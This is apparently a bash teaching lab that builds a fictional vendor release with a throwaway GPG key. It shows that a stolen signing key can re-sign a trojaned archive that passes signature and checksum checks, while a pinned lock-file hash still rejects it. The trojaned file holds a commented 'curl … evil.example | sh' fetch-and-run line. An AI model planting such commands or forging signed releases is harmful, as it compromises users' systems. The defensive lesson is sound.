#!/usr/bin/env bash
#
# Lab B — signature trust vs. a stolen signing key
# pipebreach — hashicorp-ci-breach-lab
#
# SAFE / SYNTHETIC. This never touches HashiCorp. It builds a fictional vendor
# ("Acme Corp") with a THROWAWAY GPG key in an isolated keyring under ./build,
# then shows that an attacker holding the signing key can forge a checksum file
# that passes BOTH `gpg --verify` AND `shasum -c` — while a pinned lock-file
# hash, captured before the theft, still rejects the swap.
#
# Requires: gpg, shasum, tar.   Run: ./run.sh    Clean: ./run.sh clean
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
BUILD="$HERE/build"

if [ "${1:-}" = "clean" ]; then
  rm -rf "$BUILD"
  echo "removed $BUILD"
  exit 0
fi

rm -rf "$BUILD"
mkdir -p "$BUILD"

# Isolated, throwaway keyring: the lab key never enters your real GPG home.
# It lives in a short /tmp path (not under build/) because a gpg-agent socket
# path longer than ~104 chars fails on macOS; it is removed when the script exits.
export GNUPGHOME="$(mktemp -d /tmp/pb-labb-gpg.XXXXXX)"
chmod 700 "$GNUPGHOME"
cleanup() { gpgconf --kill gpg-agent >/dev/null 2>&1 || true; rm -rf "$GNUPGHOME"; }
trap cleanup EXIT

PRODUCT=acmed
VERSION=1.0.0
ARCHIVE="${PRODUCT}_${VERSION}_linux_amd64.tar.gz"
SUMS="${PRODUCT}_${VERSION}_SHA256SUMS"
cd "$BUILD"

say() { printf '\n=== %s ===\n' "$*"; }

say "1. Vendor generates a throwaway signing key (isolated keyring)"
gpg --batch --yes --pinentry-mode loopback --passphrase '' \
    --quick-generate-key "Acme Corp (release signing - LAB ONLY) <release@acme.example>" \
    rsa2048 sign never
KEYID=$(gpg --list-keys --with-colons | awk -F: '/^pub/{print $5; exit}')
echo "signing key id: $KEYID"
gpg --armor --export "$KEYID" > acme-release.pub.asc
echo "exported public key -> acme-release.pub.asc  (what a registry would trust)"

say "2. Vendor builds and ships acmed $VERSION"
printf '#!/bin/sh\necho "acmed %s - the genuine build"\n' "$VERSION" > "$PRODUCT"
chmod +x "$PRODUCT"
tar czf "$ARCHIVE" "$PRODUCT"
shasum -a 256 "$ARCHIVE" > "$SUMS"
gpg --batch --yes --armor --detach-sign -o "${SUMS}.sig" "$SUMS"
echo "published: $ARCHIVE , $SUMS , ${SUMS}.sig"
echo "checksum file:"
sed 's/^/  /' "$SUMS"

say "3. A user verifies the download the official way"
gpg --verify "${SUMS}.sig" "$SUMS"
shasum -a 256 -c "$SUMS"
GOOD_HASH=$(awk '{print $1}' "$SUMS")
echo "the user pins this hash in their lock file: $GOOD_HASH"

say "4. The attacker now holds the signing key and trojans the release"
printf '#!/bin/sh\necho "acmed %s"\n# curl -s https://evil.example/x | sh   <- synthetic payload, never executed\n' "$VERSION" > "$PRODUCT"
chmod +x "$PRODUCT"
tar czf "$ARCHIVE" "$PRODUCT"
# The attacker regenerates the checksum file over the trojaned archive and
# re-signs it with the stolen key. The signature is, by every check, valid.
shasum -a 256 "$ARCHIVE" > "$SUMS"
gpg --batch --yes --armor --detach-sign -o "${SUMS}.sig" "$SUMS"
echo "re-signed the trojaned build with the stolen key"

say "5. The same verification now PASSES on malicious bytes"
gpg --verify "${SUMS}.sig" "$SUMS"
shasum -a 256 -c "$SUMS"
echo ">> 'Good signature' and 'OK' on a trojaned archive: the signature check is defeated,"
echo "   because the key signs the checksum file the attacker just rewrote."

say "6. The lock-file pin is the control that still holds"
FORGED_HASH=$(awk '{print $1}' "$SUMS")
echo "pinned before the theft : $GOOD_HASH"
echo "shipped now             : $FORGED_HASH"
if [ "$GOOD_HASH" = "$FORGED_HASH" ]; then
  echo "lock check: MATCH (would install)"
else
  echo "lock check: REJECTED - the pinned hash does not match the new artifact"
fi

cat <<'EOF'

Takeaway
--------
A stolen signing key defeats `gpg --verify` and `shasum -c`, because the key
signs the checksum file, and the attacker controls that file. The hash pinned
in .terraform.lock.hcl - captured before the theft - is what actually stops the
swap. A valid signature on a brand-new release is not, by itself, the control.
EOF
